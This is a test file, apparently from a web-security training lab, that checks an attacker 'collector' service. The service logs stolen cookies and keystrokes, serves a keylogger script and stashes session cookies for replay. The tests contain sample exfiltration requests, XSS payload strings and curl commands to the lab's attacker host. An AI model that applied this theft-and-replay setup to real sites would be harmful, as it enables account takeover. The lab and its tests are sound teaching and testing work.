import { beforeEach, test } from "node:test";
import assert from "node:assert/strict";
import { request } from "node:http";
import { ORIGINS, attackerTool, clearCollector, collectorLog, compose, inAttacker, waitHealthy } from "./helpers.ts";

// The attacker's collector (attacker/collector.py), published by the gateway on 127.0.0.1:8091.

const collector = new URL(ORIGINS.collector);

/** A raw request, so the Host header can be anything (fetch always sends the URL's host). */
function raw(headers: Record<string, string>, path = "/log.txt"): Promise<{ status: number; headers: Record<string, string | string[] | undefined> }> {
  return new Promise((resolve, reject) => {
    const req = request({ host: collector.hostname, port: collector.port, path, headers, timeout: 10_000 }, (res) => {
      res.resume();
      resolve({ status: res.statusCode ?? 0, headers: res.headers });
    });
    req.on("timeout", () => req.destroy(new Error("timed out")));
    req.on("error", reject);
    req.end();
  });
}

const get = (path: string, init: RequestInit = {}) => fetch(`${ORIGINS.collector}${path}`, { ...init, signal: AbortSignal.timeout(10_000) });

beforeEach(clearCollector);

test("a payload's GET and POST land in the log", async () => {
  assert.equal((await get("/c?nordvik_session=abc")).status, 204);
  const post = await get("/k", { method: "POST", headers: { "content-type": "text/plain" }, body: "erik.lund x" });
  assert.equal(post.status, 204);
  const log = await collectorLog();
  assert.match(log, /^\d{4}-\d\d-\d\dT\d\d:\d\d:\d\dZ GET \/c\?nordvik_session=abc$/m);
  assert.match(log, /POST \/k erik\.lund x/);
});

test("the attacker sees the rendered page", async () => {
  const r = await inAttacker(["curl -s http://10.68.0.20:8000/csrf/einvoice/vulnerable"]);
  assert.equal(r.code, 0, r.stderr);
  assert.ok(r.stdout.includes("http://127.0.0.1:8082/v/csrf-get/vulnerable/account/einvoice"), r.stdout);
  assert.doesNotMatch(r.stdout, /\{\{/);
  const sharing = await inAttacker(["curl -s http://10.68.0.20:8000/csrf/sharing/vulnerable"]);
  assert.doesNotMatch(sharing.stdout, /secret-scan/);
  assert.doesNotMatch(await collectorLog(), /\/csrf\//, "the attacker's own curl leaves no loot line");
  assert.equal((await get("/csrf/einvoice/vulnerable")).status, 200);
  assert.match(await collectorLog(), /GET \/csrf\/einvoice\/vulnerable$/m, "a visit from anyone else is logged");
});

test("control characters in a logged value become · and cannot forge a log line", async () => {
  await get("/k", { method: "POST", body: "a\nZ GET /forged\tb" });
  const log = await collectorLog();
  assert.match(log, /POST \/k a·Z GET \/forged·b/);
  assert.doesNotMatch(log, /^Z GET \/forged/m);
});

test("a body over 16 KB is refused and not logged", async () => {
  const r = await get("/c", { method: "POST", body: "x".repeat(16 * 1024 + 1) });
  assert.equal(r.status, 413);
  assert.doesNotMatch(await collectorLog(), /POST \/c/);
});

test("a long body is logged capped at 2000 characters", async () => {
  await get("/c", { method: "POST", body: "y".repeat(5000) });
  const line = (await collectorLog()).split("\n").find((l) => l.includes("POST /c "))!;
  assert.ok(line, "the POST is logged");
  assert.equal(line.split("POST /c ")[1]!.length, 2000);
});

test("the loot page escapes what it shows", async () => {
  // The log decodes the query (a stolen cookie reads as it was), so an unescaped page would carry live markup.
  await get(`/c?${encodeURIComponent("<b>x</b>")}`);
  assert.match(await collectorLog(), /GET \/c\?<b>x<\/b>$/m);
  const res = await get("/");
  assert.equal(res.status, 200);
  assert.match(res.headers.get("content-type") ?? "", /^text\/html; charset=utf-8/);
  const csp = res.headers.get("content-security-policy") ?? "";
  assert.match(csp, /default-src 'none'; style-src 'unsafe-inline'/);
  assert.match(csp, /frame-ancestors 'none'/);
  const page = await res.text();
  assert.match(page, /&lt;b&gt;/);
  assert.doesNotMatch(page, /<b>x/);
  assert.doesNotMatch(page, /<script/i);
  assert.match(page, /<meta http-equiv="refresh" content="3">/);
  assert.match(page, /<title>Loot<\/title>/);
});

test("k.js is served as JavaScript, and its fetch is logged", async () => {
  const res = await get("/k.js");
  assert.equal(res.status, 200);
  assert.match(res.headers.get("content-type") ?? "", /^text\/javascript/);
  const js = await res.text();
  assert.match(js, /sendBeacon/);
  assert.match(js, /document\.currentScript\.src/);
  assert.match(await collectorLog(), /GET \/k\.js/);
});

test("k.js sends the keys to /oob/<mode>/ of the page's own mode, bounded, and only for a lesson mode", async () => {
  const js = await (await get("/k.js")).text();
  // The mode comes from the page's path (/v/<variant>/<mode>/…), checked against the three modes.
  assert.match(js, /location\.pathname\.split\("\/"\)\[3\]/);
  assert.match(js, /\["vulnerable", "naive", "fixed"\]\.includes\(mode\)/);
  assert.match(js, /"\/oob\/" \+ mode \+ "\/"/);
  assert.match(js, /encodeURIComponent/);
  assert.match(js, /\.slice\(0, 120\)/, "at most 120 characters of keys per callback");
  assert.doesNotMatch(js, /"\/k"/, "no more POST /k");
});

test("a keylogger callback is shown on its mode's loot/oob page, escaped", async () => {
  await clearCollector();
  const sent = await get("/oob/vulnerable/erik.lund/%3Cb%3Elingon", { method: "POST" });
  assert.equal(sent.status, 200);
  await sent.text();
  const page = await (await get("/loot/oob/vulnerable")).text();
  assert.match(page, /<td>\/oob\/vulnerable\/erik\.lund\/&lt;b&gt;lingon<\/td>/);
  assert.doesNotMatch(page, /<b>lingon/);
});

test("every answer is nosniff and no-store; unknown paths are 404", async () => {
  for (const [path, status] of [["/", 200], ["/log.txt", 200], ["/c", 204], ["/k.js", 200], ["/nope", 404], ["/log.txt/x", 404]] as const) {
    const res = await get(path);
    assert.equal(res.status, status, path);
    assert.equal(res.headers.get("x-content-type-options"), "nosniff", path);
    assert.equal(res.headers.get("cache-control"), "no-store", path);
  }
  const txt = await get("/log.txt");
  assert.equal(txt.headers.get("content-type"), "text/plain; charset=utf-8");
});

test("the log page shows at most the last 200 lines", async () => {
  for (let i = 0; i < 210; i++) await get(`/c?n=${i}`);
  const lines = (await collectorLog()).trim().split("\n");
  assert.equal(lines.length, 200);
  assert.match(lines.at(-1)!, /GET \/c\?n=209$/);
  assert.match(lines[0]!, /GET \/c\?n=10$/);
});

test("a cross-site request is refused", async () => {
  assert.equal((await raw({ host: collector.host, "sec-fetch-site": "cross-site" })).status, 403);
  assert.equal((await raw({ host: collector.host, "sec-fetch-site": "same-site" })).status, 200, "control: same-site passes");
});

test("a wrong Host is refused", async () => {
  assert.equal((await raw({ host: collector.host })).status, 200, "control: its own host");
  assert.equal((await raw({ host: `localhost:${collector.port}` })).status, 403);
  assert.equal((await raw({ host: `evil.example:${collector.port}` })).status, 403);
});

test("nothing may frame the collector, on refusals too", async () => {
  for (const headers of [{ host: collector.host }, { host: `evil.example:${collector.port}` }]) {
    const csp = String((await raw(headers, "/")).headers["content-security-policy"] ?? "");
    assert.match(csp, /frame-ancestors 'none'/, headers.host);
  }
});

test("an /oob/ request is logged with its Authorization header, escaped, and answered 200 with no body", async () => {
  // A raw request: a tab in a header value is legal HTTP, and fetch would not let a control character through.
  const sent = await new Promise<{ status: number; body: string }>((resolve, reject) => {
    const req = request(
      {
        host: collector.hostname,
        port: collector.port,
        method: "POST",
        path: "/oob/a%0aZ%20GET%20/forged?x=1",
        timeout: 10_000,
        headers: { host: collector.host, "user-agent": "probe\tagent", authorization: `Bearer tok\ten ${"x".repeat(300)}`, "content-length": "0" },
      },
      (res) => {
        let body = "";
        res.on("data", (c) => (body += c));
        res.on("end", () => resolve({ status: res.statusCode ?? 0, body }));
      },
    );
    req.on("timeout", () => req.destroy(new Error("timed out")));
    req.on("error", reject);
    req.end();
  });
  assert.deepEqual(sent, { status: 200, body: "" });
  const lines = (await collectorLog()).trim().split("\n");
  assert.equal(lines.length, 1, "one line, no forged line");
  const line = lines[0]!;
  assert.match(line, /^\d{4}-\d\d-\d\dT\d\d:\d\d:\d\dZ POST \/oob\/a·Z%20GET%20\/forged\?x=1 from=\d+\.\d+\.\d+\.\d+ ua=\[probe·agent\] auth=\[Bearer tok·en x+\]$/, line);
  assert.equal(line.split("auth=[")[1]!.length - 1, 200, "the Authorization value is capped at 200 characters");
});

test("terminal escapes, C1 controls, line separators and bidi overrides in a logged /oob/ path become ·", async () => {
  // ESC, a C1 control (U+009B), U+2028, U+202E (right-to-left override) and U+2066 (isolate).
  await get("/oob/e%1b[2Jx%c2%9by%e2%80%a8z%e2%80%aeq%e2%81%a6r");
  const log = await collectorLog();
  assert.match(log, /GET \/oob\/e·\[2Jx·y·z·q·r from=/, log);
  // eslint-disable-next-line no-control-regex
  assert.doesNotMatch(log, new RegExp("[\\x1b\\x9b\\u2028\\u202e\\u2066]"));
});

test("GET and HEAD /oob/ are logged and answered 200 too; a path that only starts with /oob is not an /oob/ request", async () => {
  assert.equal((await get("/oob/one")).status, 200);
  assert.equal((await get("/oob/two", { method: "HEAD" })).status, 200);
  assert.equal((await get("/oobx")).status, 404);
  assert.equal((await get("/oob")).status, 404);
  const log = await collectorLog();
  assert.match(log, /GET \/oob\/one from=\S+ ua=\[[^\]]*\] auth=\[\]$/m);
  assert.match(log, /HEAD \/oob\/two from=/);
  assert.doesNotMatch(log, /oobx/);
});

// --- A02's use-cookie stash (R15): POST /use-cookie/<variant>/<mode> from the attacker's shell, then
// GET /phish/use-cookie-<variant>/<mode> in the Victim pane sets the cookie and lands on the target ---

const USE_COOKIE = [
  { variant: "cleartext-login", cookie: "nordvik_portal_session", landing: "overview" },
  { variant: "ecb-prefs-cookie", cookie: "nordvik_prefs", landing: "backoffice" },
  { variant: "jwt-alg-none", cookie: "nordvik_try_token", landing: "api" },
  { variant: "jwt-weak-secret", cookie: "nordvik_try_token", landing: "api" },
  { variant: "token-in-localstorage", cookie: "nordvik_try_token", landing: "api" },
  { variant: "mfa-code-brute-force", cookie: "nordvik_portal_session", landing: "invoices" },
] as const;
// Task 5: the shop's lessons (the shop's origin, and the Club's cookie sits on its own sub-path).
const SHOP_USE_COOKIE = [
  { variant: "nosqli-login-bypass", cookie: "nordvik_club", landing: "club", cookiePath: (mode: string) => `/v/nosqli-login-bypass/${mode}/club` },
  { variant: "xss-cookie-theft", cookie: "nordvik_session", landing: "admin", cookiePath: (mode: string) => `/v/xss-cookie-theft/${mode}/` },
] as const;
const LOGOUT = ["nordvik_portal_session", "nordvik_portal_remember"] as const;
const VARIANTS = [...USE_COOKIE.map((u) => u.variant), ...SHOP_USE_COOKIE.map((u) => u.variant), "session-logout", "random-share-link"] as const;
const MODES = ["vulnerable", "naive", "fixed"] as const;
const STASHED = "Zm9vYmFy.YmF6_-+/=%7E"; // fake, in the stash's alphabet

const landing = (variant: string, mode: string) => get(`/phish/use-cookie-${variant}/${mode}`, { redirect: "manual" });
/** The collector's own restart empties the stash (it lives in memory): the only way to start from "nothing stashed". */
async function freshCollector(): Promise<void> {
  const r = await compose("restart", "attacker");
  assert.equal(r.code, 0, r.stderr);
  await waitHealthy("attacker");
}
/** POST a stash from a container's own address, as that service would; the status the collector answered. */
async function stashFrom(service: "victim" | "portal", path: string, body: string): Promise<number> {
  const js = `const r = require("node:http").request({ host: "10.68.0.20", port: 8000, path: ${JSON.stringify(path)}, method: "POST", headers: { "content-type": "text/plain" } }, (res) => { console.log(res.statusCode); res.resume(); }); r.on("error", () => console.log("error")); r.end(${JSON.stringify(body)});`;
  const r = await compose("exec", "-T", service, "node", "-e", js);
  return Number(r.stdout.trim());
}
/** POST a stash from the attacker's own shell with curl (a raw status, for the refusals). */
async function stashRaw(path: string, producer: string): Promise<number> {
  const r = await inAttacker([`${producer} | curl -s -o /dev/null -w '%{http_code}' --data-binary @- http://10.68.0.20:8000${path}`]);
  return Number(r.stdout.trim());
}

test("a use-cookie stash is accepted only from the attacker", { timeout: 180_000 }, async () => {
  await freshCollector();
  for (const service of ["victim", "portal"] as const) {
    assert.equal(await stashFrom(service, "/use-cookie/ecb-prefs-cookie/vulnerable", STASHED), 403, service);
  }
  // Nor through the gateway's published port: the gateway's address is not the attacker's.
  assert.equal((await get("/use-cookie/ecb-prefs-cookie/vulnerable", { method: "POST", body: STASHED })).status, 403);
  for (const variant of VARIANTS) for (const mode of MODES) assert.equal((await landing(variant, mode)).status, 404, `nothing was stored for ${variant}/${mode}`);
  assert.doesNotMatch(await collectorLog(), /use-cookie:|POST /, "the refusals leave no log line");
});

test("without a stash it is 404", { timeout: 180_000 }, async () => {
  await freshCollector();
  for (const variant of VARIANTS) {
    for (const mode of MODES) {
      const res = await landing(variant, mode);
      assert.equal(res.status, 404, `${variant}/${mode}`);
      assert.match(res.headers.get("content-type") ?? "", /^text\/plain/);
      assert.equal(await res.text(), "Nothing stashed for this lesson and mode yet.");
      assert.equal(res.headers.get("set-cookie"), null);
    }
  }
  assert.equal((await landing("ecb-prefs-cookie", "odd")).status, 404, "an unknown mode");
  assert.equal((await get("/phish/use-cookie/vulnerable", { redirect: "manual" })).status, 404, "the old route with no variant");
  assert.equal((await landing("no-such-variant", "vulnerable")).status, 404, "an unknown variant");
});

test("a stash is refused for an unknown variant, a bad mode, a value with a space, and 1025 characters", async () => {
  const ok = "printf %s abc";
  assert.equal(await stashRaw("/use-cookie/no-such-variant/vulnerable", ok), 400);
  assert.equal(await stashRaw("/use-cookie/ecb-prefs-cookie/odd", ok), 400);
  assert.equal(await stashRaw("/use-cookie/ecb-prefs-cookie/vulnerable", "printf 'a b'"), 400);
  assert.equal(await stashRaw("/use-cookie/ecb-prefs-cookie/vulnerable", "printf 'a;b'"), 400, "no cookie attribute can ride along");
  assert.equal(await stashRaw("/use-cookie/ecb-prefs-cookie/vulnerable", "printf ''"), 400, "empty");
  assert.equal(await stashRaw("/use-cookie/ecb-prefs-cookie/vulnerable", "head -c 1025 /dev/zero | tr '\\0' a"), 400);
  assert.equal(await stashRaw("/use-cookie/ecb-prefs-cookie/vulnerable", "head -c 1024 /dev/zero | tr '\\0' a"), 204, "control: 1024 is the limit");
});

for (const { variant, cookie, landing: page } of USE_COOKIE) {
  test(`phish/use-cookie-${variant}/<mode> sets the stashed ${cookie} on the ${variant} path, HttpOnly, and 303s to ${page}`, async () => {
    // From the attacker's shell, as a lesson does: the helper, then the page. One entry per mode.
    for (const mode of MODES) await attackerTool("use-cookie.py", `${variant}/${mode}`, `${cookie}=${STASHED}-${mode}`);
    for (const mode of MODES) {
      const res = await landing(variant, mode);
      assert.equal(res.status, 303, mode);
      assert.deepEqual(res.headers.getSetCookie(), [`${cookie}=${STASHED}-${mode}; Path=/v/${variant}/${mode}/; HttpOnly; SameSite=Lax`], "the name= prefix is dropped and the value is set as it was stashed");
      assert.equal(res.headers.get("location"), `${ORIGINS.portal}/v/${variant}/${mode}/${page}`);
      assert.equal(res.headers.get("cache-control"), "no-store");
      assert.equal((await landing(variant, mode)).status, 303, "the stash is kept after use, so a reload works");
    }
  });
}

test("random-share-link: the stash is a share token, and the page 303s to its share link without a cookie", async () => {
  for (const mode of MODES) await attackerTool("use-cookie.py", `random-share-link/${mode}`, `Ab_-9${mode.length}`);
  for (const mode of MODES) {
    const res = await landing("random-share-link", mode);
    assert.equal(res.status, 303, mode);
    assert.deepEqual(res.headers.getSetCookie(), [], "no cookie: the link is the key");
    assert.equal(res.headers.get("location"), `${ORIGINS.portal}/v/random-share-link/${mode}/share/Ab_-9${mode.length}`);
    assert.equal(res.headers.get("cache-control"), "no-store");
  }
  for (const bad of ["printf ../x", "printf a.b", "printf a/b", "printf 'a%2fb'", "printf 'a=b'", "head -c 129 /dev/zero | tr '\\0' a"]) {
    assert.equal(await stashRaw("/use-cookie/random-share-link/vulnerable", bad), 400, bad);
  }
  assert.equal(await stashRaw("/use-cookie/random-share-link/vulnerable", "head -c 128 /dev/zero | tr '\\0' a"), 204, "control: 128 is the limit");
  assert.match(await collectorLog(), /use-cookie: random-share-link\/vulnerable share link \(128 chars\)$/m);
});

test("a trailing newline or CRLF is dropped from the stashed value", async () => {
  assert.equal(await stashRaw("/use-cookie/ecb-prefs-cookie/vulnerable", "printf 'abc\\r\\n'"), 204);
  assert.deepEqual((await landing("ecb-prefs-cookie", "vulnerable")).headers.getSetCookie(), ["nordvik_prefs=abc; Path=/v/ecb-prefs-cookie/vulnerable/; HttpOnly; SameSite=Lax"]);
  assert.equal(await stashRaw("/use-cookie/ecb-prefs-cookie/vulnerable", "printf 'abc\\n\\n'"), 400, "only one newline is dropped");
});

test("a stash belongs to its lesson: another lesson's page for the same mode has nothing, and the last stash of one lesson and mode wins", async () => {
  await freshCollector();
  await attackerTool("use-cookie.py", "ecb-prefs-cookie/naive", "first-value");
  await attackerTool("use-cookie.py", "jwt-alg-none/naive", "second-value");
  const jwt = await landing("jwt-alg-none", "naive");
  assert.equal(jwt.status, 303);
  assert.equal(jwt.headers.get("location"), `${ORIGINS.portal}/v/jwt-alg-none/naive/api`);
  assert.deepEqual(jwt.headers.getSetCookie(), ["nordvik_try_token=second-value; Path=/v/jwt-alg-none/naive/; HttpOnly; SameSite=Lax"]);
  const ecb = await landing("ecb-prefs-cookie", "naive");
  assert.deepEqual(ecb.headers.getSetCookie(), ["nordvik_prefs=first-value; Path=/v/ecb-prefs-cookie/naive/; HttpOnly; SameSite=Lax"], "the other lesson's stash was not replaced");
  assert.equal((await landing("jwt-weak-secret", "naive")).status, 404, "a lesson that stashed nothing has nothing, whatever another one stashed");
  await attackerTool("use-cookie.py", "jwt-alg-none/naive", "third-value");
  assert.deepEqual((await landing("jwt-alg-none", "naive")).headers.getSetCookie(), ["nordvik_try_token=third-value; Path=/v/jwt-alg-none/naive/; HttpOnly; SameSite=Lax"]);
});

test("the log line names the cookie but never holds the value", async () => {
  await attackerTool("use-cookie.py", "ecb-prefs-cookie/vulnerable", "TOP-SECRET-LOOKING-VALUE-1234");
  const log = await collectorLog();
  assert.match(log, /^\d{4}-\d\d-\d\dT\d\d:\d\d:\d\dZ use-cookie: ecb-prefs-cookie\/vulnerable nordvik_prefs \(29 chars\)$/m);
  await landing("ecb-prefs-cookie", "vulnerable");
  assert.doesNotMatch(await collectorLog(), /TOP-SECRET-LOOKING-VALUE-1234/);
});

test("the use-cookie page keeps the collector's /phish/ framing rules, and the stash route has no GET", async () => {
  await attackerTool("use-cookie.py", "ecb-prefs-cookie/fixed", "abc");
  const res = await landing("ecb-prefs-cookie", "fixed");
  assert.match(res.headers.get("content-security-policy") ?? "", /frame-ancestors http:\/\/127\.0\.0\.1:\d+/);
  assert.equal((await get("/use-cookie/ecb-prefs-cookie/fixed", { redirect: "manual" })).status, 404);
});

for (const { variant, cookie, landing: page, cookiePath } of SHOP_USE_COOKIE) {
  test(`phish/use-cookie-${variant}/<mode> sets ${cookie} on ${cookiePath("<mode>")} and 303s to the shop's ${page}`, async () => {
    for (const mode of MODES) await attackerTool("use-cookie.py", `${variant}/${mode}`, `${cookie}=${STASHED}-${mode}`);
    for (const mode of MODES) {
      const res = await landing(variant, mode);
      assert.equal(res.status, 303, mode);
      assert.deepEqual(res.headers.getSetCookie(), [`${cookie}=${STASHED}-${mode}; Path=${cookiePath(mode)}; HttpOnly; SameSite=Lax`]);
      assert.equal(res.headers.get("location"), `${ORIGINS.shop}/v/${variant}/${mode}/${page}`, "the shop's origin, not the portal's");
      assert.equal(res.headers.get("cache-control"), "no-store");
    }
  });
}

test("session-logout: two stashes (session, then remember-me) become two cookies on one page; the prefix is required and picks the name", async () => {
  await freshCollector();
  const [session, remember] = LOGOUT;
  assert.equal(await stashRaw("/use-cookie/session-logout/naive", "printf 'abc'"), 400, "no name= prefix");
  assert.equal(await stashRaw("/use-cookie/session-logout/naive", "printf 'nordvik_prefs=abc'"), 400, "a name the lesson does not set");
  assert.equal(await stashRaw("/use-cookie/session-logout/naive", `printf '${session}=a;b'`), 400, "no attribute rides along");
  assert.equal((await landing("session-logout", "naive")).status, 404, "refusals stash nothing");
  await attackerTool("use-cookie.py", "session-logout/naive", `${session}=sess-1`);
  const first = await landing("session-logout", "naive");
  // A session-only replay also expires the remember-me cookie on the same path: a browser that kept one from an
  // earlier replay would otherwise sign in with it, a result the stolen session never gave.
  const expired = `${remember}=; Path=/v/session-logout/naive/; Max-Age=0; HttpOnly; SameSite=Lax`;
  assert.deepEqual(first.headers.getSetCookie(), [`${session}=sess-1; Path=/v/session-logout/naive/; HttpOnly; SameSite=Lax`, expired]);
  assert.equal(first.headers.get("location"), `${ORIGINS.portal}/v/session-logout/naive/invoices`);
  await attackerTool("use-cookie.py", "session-logout/naive", `${remember}=rem-1`);
  assert.deepEqual((await landing("session-logout", "naive")).headers.getSetCookie(), [
    `${session}=sess-1; Path=/v/session-logout/naive/; HttpOnly; SameSite=Lax`,
    `${remember}=rem-1; Path=/v/session-logout/naive/; HttpOnly; SameSite=Lax`,
  ]);
  assert.equal((await landing("session-logout", "fixed")).status, 404, "per mode");
  await attackerTool("use-cookie.py", "session-logout/naive", `${session}=sess-2`);
  // The session is the first cookie of a jar: stashing it starts a new jar, so an earlier run's remember-me cookie
  // (alive for 10 minutes) never rides along with a "session only" replay.
  assert.deepEqual((await landing("session-logout", "naive")).headers.getSetCookie(), [`${session}=sess-2; Path=/v/session-logout/naive/; HttpOnly; SameSite=Lax`, expired], "the last stash of a cookie wins, and a new session drops the old remember-me");
  const log = await collectorLog();
  assert.match(log, /use-cookie: session-logout\/naive nordvik_portal_remember \(5 chars\)$/m);
  assert.doesNotMatch(log, /sess-1|rem-1|sess-2/);
});

test("a stash for one of the new lessons does not land on another's page", async () => {
  await freshCollector();
  await attackerTool("use-cookie.py", "xss-cookie-theft/vulnerable", "nordvik_session=shopvalue");
  await attackerTool("use-cookie.py", "nosqli-login-bypass/vulnerable", "clubvalue");
  for (const other of ["mfa-code-brute-force", "session-logout", "cleartext-login"]) assert.equal((await landing(other, "vulnerable")).status, 404, other);
  assert.deepEqual((await landing("xss-cookie-theft", "vulnerable")).headers.getSetCookie(), ["nordvik_session=shopvalue; Path=/v/xss-cookie-theft/vulnerable/; HttpOnly; SameSite=Lax"]);
  assert.deepEqual((await landing("nosqli-login-bypass", "vulnerable")).headers.getSetCookie(), ["nordvik_club=clubvalue; Path=/v/nosqli-login-bypass/vulnerable/club; HttpOnly; SameSite=Lax"]);
});

test("the new entries refuse the same bad values as the old ones, and 1024 characters is the limit", async () => {
  for (const variant of ["nosqli-login-bypass", "xss-cookie-theft", "mfa-code-brute-force"]) {
    assert.equal(await stashRaw(`/use-cookie/${variant}/odd`, "printf abc"), 400, `${variant}: a bad mode`);
    assert.equal(await stashRaw(`/use-cookie/${variant}/fixed`, "printf 'a b'"), 400, `${variant}: a space`);
    assert.equal(await stashRaw(`/use-cookie/${variant}/fixed`, "printf 'a;b'"), 400, `${variant}: a semicolon`);
    assert.equal(await stashRaw(`/use-cookie/${variant}/fixed`, "printf 'a\\rb'"), 400, `${variant}: a CR`);
    assert.equal(await stashRaw(`/use-cookie/${variant}/fixed`, "head -c 1025 /dev/zero | tr '\\0' a"), 400, `${variant}: 1025`);
    assert.equal(await stashRaw(`/use-cookie/${variant}/fixed`, "head -c 1024 /dev/zero | tr '\\0' a"), 204, `${variant}: 1024`);
  }
});

test("two 1024-character session-logout stashes (the longest allowed) still land with a 303 through the gateway, both cookies set", async () => {
  await freshCollector();
  await attackerTool("use-cookie.py", "session-logout/vulnerable", `nordvik_portal_session=${"a".repeat(1024)}`);
  await attackerTool("use-cookie.py", "session-logout/vulnerable", `nordvik_portal_remember=${"b".repeat(1024)}`);
  const res = await landing("session-logout", "vulnerable");
  assert.equal(res.status, 303, "a demo must never answer 502");
  assert.equal(res.headers.getSetCookie().length, 2);
  assert.equal(res.headers.get("location"), `${ORIGINS.portal}/v/session-logout/vulnerable/invoices`);
});

// --- D2: the out-of-band callbacks of one mode, GET /loot/oob/<mode>, shown in the Victim pane ---

const view = async (mode: string) => {
  const res = await get(`/loot/oob/${mode}`);
  return { res, page: await res.text() };
};
/** The table's body rows, each as its cells' raw HTML. */
const rows = (page: string) =>
  [...(/<tbody>([\s\S]*?)<\/tbody>/.exec(page)?.[1] ?? "").matchAll(/<tr>([\s\S]*?)<\/tr>/g)].map((m) => [...m[1]!.matchAll(/<td[^>]*>([\s\S]*?)<\/td>/g)].map((c) => c[1]!));
/** Each body row's User-Agent cell as written: its attributes and its text. */
const uaCells = (page: string) => [...page.matchAll(/<td class="ua"( title="[^"]*")>([^<]*)<\/td>/g)].map((m) => ({ title: m[1]!, text: m[2]! }));

test("the view shows a callback of its mode only, with the Authorization value marked", async () => {
  const auth = "Bearer LEDGERLY-DEMO-KEY-NOT-REAL"; // secret-scan:allow (a fake demo value)
  assert.equal((await get("/oob/vulnerable/NV-2026-0042.pdf", { headers: { authorization: auth, "user-agent": "Nordvik-Importer/2.1" } })).status, 200);
  assert.equal((await get("/oob/naive/NV-2026-0042.pdf", { headers: { authorization: "Bearer naive-only" } })).status, 200);
  // Lines that are not callbacks of the mode: a payload hit that names the path, and an /oob/ path of no mode.
  await get(`/c?${encodeURIComponent("x /oob/vulnerable/forged from=1.2.3.4 ua=[a] auth=[b]")}`);
  await get("/oob/vulnerablex/y");
  const { res, page } = await view("vulnerable");
  assert.equal(res.status, 200);
  assert.match(res.headers.get("content-type") ?? "", /^text\/html; charset=utf-8/);
  const csp = res.headers.get("content-security-policy") ?? "";
  assert.match(csp, /^default-src 'none'; script-src 'self'; style-src 'unsafe-inline'/, csp);
  assert.match(csp, new RegExp(`frame-ancestors ${ORIGINS.presenter.replace(/[.]/g, "\\.")}`), "the gateway lets the presenter frame it");
  assert.equal(res.headers.get("cache-control"), "no-store");
  assert.match(page, /<title>Callbacks · vulnerable<\/title>/);
  assert.match(page, /<meta http-equiv="refresh" content="3">/);
  assert.match(page, /<html lang="en" data-presenter-origin="http:\/\/127\.0\.0\.1:\d+">/, "reports its address to the presenter");
  assert.match(page, /<script src="\/pages\/frame\.js" defer><\/script>/);
  assert.deepEqual([...page.matchAll(/<th[^>]*>([^<]*)<\/th>/g)].map((m) => m[1]), ["Time", "Method", "Path", "From", "Authorization", "User-Agent"]);
  const body = rows(page);
  assert.equal(body.length, 1, page);
  const [time, method, path, from, authCell, ua] = body[0]!;
  assert.match(time!, /^\d\d:\d\d:\d\d$/);
  assert.equal(method, "GET");
  assert.equal(path, "/oob/vulnerable/NV-2026-0042.pdf");
  assert.match(from!, /^10\.68\.0\.\d+$/);
  assert.equal(authCell, `<mark>${auth}</mark>`);
  assert.equal(ua, "Nordvik-Importer/2.1");
  // The User-Agent is one line (ellipsis); its full value is in the cell's title.
  assert.deepEqual(uaCells(page), [{ title: ' title="Nordvik-Importer/2.1"', text: "Nordvik-Importer/2.1" }]);
  assert.match(page, /<p>1 callback to \/oob\/vulnerable\/ · newest first<\/p>/);
  assert.doesNotMatch(page, /naive-only|forged|vulnerablex/);
  // The view itself is not a callback, and it is not logged.
  assert.doesNotMatch(await collectorLog(), /loot/);
  const naive = rows((await view("naive")).page);
  assert.equal(naive.length, 1);
  assert.equal(naive[0]![4], "<mark>Bearer naive-only</mark>");
  const fixed = await view("fixed");
  assert.equal(rows(fixed.page).length, 0);
  assert.match(fixed.page, /No callbacks for fixed yet\./);
});

test("a callback whose path holds <script> is shown as text", async () => {
  await get(`/oob/vulnerable/${encodeURIComponent("<script>alert(1)</script>")}`, { headers: { authorization: "<img src=x onerror=alert(2)>", "user-agent": '"><b>ua</b>' } });
  const { page } = await view("vulnerable");
  const [row] = rows(page);
  assert.equal(row![2], "/oob/vulnerable/&lt;script&gt;alert(1)&lt;/script&gt;");
  assert.equal(row![4], "<mark>&lt;img src=x onerror=alert(2)&gt;</mark>");
  assert.equal(row![5], "&quot;&gt;&lt;b&gt;ua&lt;/b&gt;");
  assert.deepEqual(uaCells(page)[0], { title: ' title="&quot;&gt;&lt;b&gt;ua&lt;/b&gt;"', text: "&quot;&gt;&lt;b&gt;ua&lt;/b&gt;" }, "the title is escaped too");
  assert.equal([...page.matchAll(/<script\b/gi)].length, 1, "the one script is frame.js");
  assert.doesNotMatch(page, /<img|<b>/i);
});

test("the view shows the last 20 callbacks of its mode, newest first", async () => {
  for (let i = 1; i <= 25; i += 1) await get(`/oob/naive/n${i}`);
  const body = rows((await view("naive")).page);
  assert.equal(body.length, 20);
  assert.deepEqual(body.map((r) => r[2]), Array.from({ length: 20 }, (_, k) => `/oob/naive/n${25 - k}`));
  assert.match((await view("naive")).page, /<p>20 callbacks to \/oob\/naive\/ · newest first<\/p>/);
});

test("a path cannot forge the From, User-Agent or Authorization column: whitespace in it is logged percent-encoded", async () => {
  // %20 and a no-break space (U+00A0) would otherwise put a fake ` from=… ua=[…] auth=[…]` into the line.
  await get("/oob/vulnerable/x%20from=9.9.9.9%20ua=[forged-ua]%20auth=[forged-auth]", { headers: { authorization: "Bearer real", "user-agent": "real-ua" } });
  await get("/oob/vulnerable/y%C2%A0from=8.8.8.8%C2%A0ua=[nbsp]%C2%A0auth=[nbsp]", { headers: { authorization: "Bearer real2", "user-agent": "real-ua2" } });
  const log = await collectorLog();
  assert.match(log, /GET \/oob\/vulnerable\/x%20from=9\.9\.9\.9%20ua=\[forged-ua\]%20auth=\[forged-auth\] from=10\.68\.0\.\d+ ua=\[real-ua\] auth=\[Bearer real\]$/m, log);
  assert.match(log, /GET \/oob\/vulnerable\/y%C2%A0from=8\.8\.8\.8%C2%A0ua=\[nbsp\]%C2%A0auth=\[nbsp\] from=10\.68\.0\.\d+ /m, log);
  const body = rows((await view("vulnerable")).page);
  assert.equal(body.length, 2);
  assert.deepEqual(body.map((r) => [r[3]!.replace(/\d+$/, "N"), r[4], r[5]]), [
    ["10.68.0.N", "<mark>Bearer real2</mark>", "real-ua2"],
    ["10.68.0.N", "<mark>Bearer real</mark>", "real-ua"],
  ]);
  assert.equal(body[1]![2], "/oob/vulnerable/x%20from=9.9.9.9%20ua=[forged-ua]%20auth=[forged-auth]");
});

test("the view answers only /loot/oob/<mode>: another mode, a trailing slash or more path is 404", async () => {
  for (const path of ["/loot/oob/other", "/loot/oob/vulnerable/", "/loot/oob/vulnerable/x", "/loot/oob/", "/loot/oob", "/loot/", "/loot/oob/VULNERABLE"]) {
